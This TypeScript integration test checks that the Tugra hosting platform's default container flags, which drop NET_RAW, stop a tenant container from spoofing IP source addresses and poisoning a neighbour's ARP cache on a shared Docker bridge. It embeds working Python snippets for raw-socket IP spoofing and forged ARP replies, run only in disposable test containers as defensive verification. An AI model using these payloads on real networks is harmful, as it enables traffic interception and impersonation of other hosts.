/**
 * NET_RAW on a REAL Docker daemon: the experiment that showed a tenant container could forge a source address and poison a neighbour's ARP
 * cache on a shared bridge, run against the flags and the compose override Tugra itself generates. Skipped when there is no docker daemon,
 * no `docker compose`, or the images are not already on the machine (never pulled by a test).
 *
 *  - with Tugra's default (classic `docker run` flags, compose override), BOTH a forged-source datagram and an ARP reply fail with
 *    "Operation not permitted", and the neighbour's ARP entry is untouched;
 *  - with the instance owner's opt-in the capability is Docker's default again and both succeed: that is what the switch means, and the
 *    behaviour the panel and API text describe;
 *  - what ordinary apps do is unaffected: TCP/UDP between containers and `ping` (Docker lets it use unprivileged ICMP sockets).
 */
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { composeOverride } from "./compose-script";
import { netRawFlags } from "./net-raw";
import type { AppSpec } from "./deploy-script";

const IMAGE = "python:3.12-slim";
const PING_IMAGE = "alpine:latest";
const docker = (...a: string[]) => spawnSync("docker", a, { encoding: "utf8", timeout: 180_000 });
const have = [IMAGE, PING_IMAGE].every((i) => docker("image", "inspect", i).status === 0) && docker("compose", "version").status === 0;
const d = have ? describe : describe.skip;

// forge the source address of a UDP datagram (a raw IP socket)
const FORGE = `
import socket,struct,sys
src,dst,port=sys.argv[1],sys.argv[2],int(sys.argv[3])
payload=b"forged"
s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_RAW)
udp=struct.pack("!HHHH",40000,port,8+len(payload),0)+payload
ip=struct.pack("!BBHHHBBH4s4s",0x45,0,20+len(udp),1,0,64,socket.IPPROTO_UDP,0,socket.inet_aton(src),socket.inet_aton(dst))
s.sendto(ip+udp,(dst,0)); print("sent")
`;
// an ARP reply that says "the victim's address is at MY hardware address", sent to the target
const ARP = `
import socket,struct,sys
vip,tip,tmac,amac=sys.argv[1:5]
m=lambda x: bytes(int(b,16) for b in x.split(":"))
s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW); s.bind(("eth0",0))
eth=m(tmac)+m(amac)+b"\\x08\\x06"
arp=struct.pack("!HHBBH",1,0x0800,6,4,2)+m(amac)+socket.inet_aton(vip)+m(tmac)+socket.inet_aton(tip)
s.send(eth+arp); print("sent")
`;
const RECEIVE = `
import socket,sys
port=int(sys.argv[1])
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.bind(("0.0.0.0",port)); s.settimeout(6)
try:
    d,a=s.recvfrom(100); open("/tmp/seen-%d"%port,"w").write(a[0])
except Exception as e: open("/tmp/seen-%d"%port,"w").write("none")
`;

d("raw sockets of a tenant container (real Docker)", () => {
  const tag = Math.random().toString(36).slice(2, 8);
  const net = `tugra-it-nr-${tag}`;
  const name = (n: string) => `${net}-${n}`;
  const app = { id: "abc", source: "COMPOSE", env: {}, hostPort: null, containerPort: null } as AppSpec;
  let work = "";

  const ipOf = (c: string) => docker("inspect", "-f", `{{(index .NetworkSettings.Networks "${net}").IPAddress}}`, c).stdout.trim();
  const macOf = (c: string) => docker("inspect", "-f", `{{(index .NetworkSettings.Networks "${net}").MacAddress}}`, c).stdout.trim();
  const arpOf = (target: string, ip: string) => docker("exec", target, "sh", "-c", `awk '$1=="${ip}"{print $4}' /proc/net/arp`).stdout.trim();
  const talk = (target: string, ip: string) => docker("exec", target, "python3", "-c", `import socket;x=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);x.sendto(b"hi",("${ip}",5000))`);

  /** An attacker container started with exactly the flags Tugra gives a classic app (owner opt-in or not). */
  const attacker = (n: string, spec: Partial<AppSpec>) => docker("run", "-d", "--name", name(n), "--network", net, ...netRawFlags({ ...app, ...spec }).split(" ").filter(Boolean), IMAGE, "sleep", "300");

  beforeAll(() => {
    work = mkdtempSync(join(tmpdir(), "tugra-nr-"));
    expect(docker("network", "create", net).status).toBe(0);
    for (const n of ["victim", "target"]) expect(docker("run", "-d", "--name", name(n), "--network", net, IMAGE, "sleep", "300").status).toBe(0);
  }, 120_000);
  afterAll(() => {
    if (!have) return;
    for (const n of ["victim", "target", "default", "owner", "dc"]) docker("rm", "-f", name(n));
    docker("compose", "-p", `tugra_it_nr_${tag}`, "-f", join(work, "compose.yml"), "down", "-v", "--remove-orphans");
    docker("network", "rm", net);
    if (work) rmSync(work, { recursive: true, force: true });
  }, 120_000);

  let port = 9100;
  const forge = (att: string) => {
    const p = String(++port); // a listener of its own per attempt: an earlier one that is still waiting cannot take the datagram
    docker("exec", "-d", name("target"), "python3", "-c", RECEIVE, p);
    spawnSync("sleep", ["1"]);
    const r = docker("exec", name(att), "python3", "-c", FORGE, ipOf(name("victim")), ipOf(name("target")), p);
    spawnSync("sleep", ["2"]);
    return { r, seen: docker("exec", name("target"), "sh", "-c", `cat /tmp/seen-${p} 2>/dev/null`).stdout.trim() };
  };
  const poison = (att: string) => {
    talk(name("target"), ipOf(name("victim"))); // the target's ARP cache holds the victim's real hardware address
    spawnSync("sleep", ["1"]);
    const before = arpOf(name("target"), ipOf(name("victim")));
    const r = docker("exec", name(att), "python3", "-c", ARP, ipOf(name("victim")), ipOf(name("target")), macOf(name("target")), macOf(name(att)));
    spawnSync("sleep", ["1"]);
    return { r, before, after: arpOf(name("target"), ipOf(name("victim"))) };
  };

  it("Tugra's default: the classic run line's flags stop a forged source address and a forged ARP reply", () => {
    expect(netRawFlags(app)).toBe("--cap-drop NET_RAW");
    expect(attacker("default", {}).status).toBe(0);
    const f = forge("default");
    expect(f.r.stderr + f.r.stdout).toMatch(/Operation not permitted|PermissionError/);
    expect(f.seen).not.toBe(ipOf(name("victim")));
    const p = poison("default");
    expect(p.r.stderr + p.r.stdout).toMatch(/Operation not permitted|PermissionError/);
    expect(p.after).toBe(p.before);
    expect(p.before).toBe(macOf(name("victim")));
  }, 120_000);

  it("the owner's opt-in gives Docker's default back: both succeed (what the panel and API text say the switch does)", () => {
    expect(netRawFlags({ ...app, allowPrivilegedDockerOptions: true })).toBe("");
    expect(attacker("owner", { allowPrivilegedDockerOptions: true }).status).toBe(0);
    const f = forge("owner");
    expect(f.r.stderr + f.r.stdout).toContain("sent");
    expect(f.seen).toBe(ipOf(name("victim")));
    const p = poison("owner");
    expect(p.r.stdout).toContain("sent");
    expect(p.after).toBe(macOf(name("owner")));
  }, 120_000);

  it("a compose stack: the override Tugra writes gives every service the same protection", () => {
    mkdirSync(work, { recursive: true });
    const composeFile = `services:\n  v:\n    image: ${IMAGE}\n    command: ["sleep", "300"]\n  t:\n    image: ${IMAGE}\n    command: ["sleep", "300"]\n  a:\n    image: ${IMAGE}\n    command: ["sleep", "300"]\n`;
    writeFileSync(join(work, "compose.yml"), composeFile);
    writeFileSync(join(work, "override.yml"), composeOverride({ ...app, composeFile } as AppSpec));
    const proj = `tugra_it_nr_${tag}`;
    const up = docker("compose", "-p", proj, "-f", join(work, "compose.yml"), "-f", join(work, "override.yml"), "up", "-d");
    expect(up.status).toBe(0);
    const cn = (s: string) => `${proj}-${s}-1`;
    const ipC = (s: string) => docker("inspect", "-f", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", cn(s)).stdout.trim();
    const forged = docker("exec", cn("a"), "python3", "-c", FORGE, ipC("v"), ipC("t"), "9999");
    expect(forged.stderr + forged.stdout).toMatch(/Operation not permitted|PermissionError/);
    const macA = docker("inspect", "-f", "{{range .NetworkSettings.Networks}}{{.MacAddress}}{{end}}", cn("a")).stdout.trim();
    const macT = docker("inspect", "-f", "{{range .NetworkSettings.Networks}}{{.MacAddress}}{{end}}", cn("t")).stdout.trim();
    const arp = docker("exec", cn("a"), "python3", "-c", ARP.replace('"eth0"', '"eth0"'), ipC("v"), ipC("t"), macT, macA);
    expect(arp.stderr + arp.stdout).toMatch(/Operation not permitted|PermissionError/);
  }, 180_000);

  it("what ordinary apps do is unaffected: container-to-container TCP and ping work without the capability", () => {
    const target = ipOf(name("target"));
    const ping = docker("run", "--rm", "--network", net, ...netRawFlags(app).split(" "), PING_IMAGE, "ping", "-c", "1", "-W", "3", target);
    expect(ping.status).toBe(0);
    docker("exec", "-d", name("target"), "python3", "-c", "import socket;s=socket.socket();s.bind(('0.0.0.0',8081));s.listen(1);c,_=s.accept();c.sendall(b'ok')");
    spawnSync("sleep", ["1"]);
    const tcp = docker("run", "--rm", "--network", net, ...netRawFlags(app).split(" "), IMAGE, "python3", "-c", `import socket;s=socket.create_connection(("${target}",8081),5);print(s.recv(2).decode())`);
    expect(tcp.stdout.trim()).toBe("ok");
  }, 120_000);
});
